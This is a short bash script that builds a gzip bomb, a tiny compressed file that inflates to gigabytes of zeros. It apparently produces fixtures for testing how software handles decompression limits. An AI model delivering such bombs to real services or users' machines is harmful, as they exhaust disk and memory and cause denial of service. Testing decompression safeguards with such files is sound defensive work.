#!/usr/bin/env bash
# Generate a gzip bomb: a small .gz that decompresses to a large payload of zeros.
# Usage: ./generate.sh [output.gz] [inflated_size_GB]
#   ./generate.sh                 -> bomb1.gz, ~1 MB on disk / 1 GB inflated
#   ./generate.sh bomb2.gz 5      -> bomb2.gz, 5 GB inflated
set -euo pipefail
OUT="${1:-$(dirname "$0")/bomb1.gz}"
SIZE_GB="${2:-1}"
bytes=$(( SIZE_GB * 1024 * 1024 * 1024 ))
head -c "$bytes" /dev/zero | gzip -9 > "$OUT"
echo "wrote $OUT ($(du -h "$OUT" | cut -f1) on disk, ${SIZE_GB} GB inflated)"
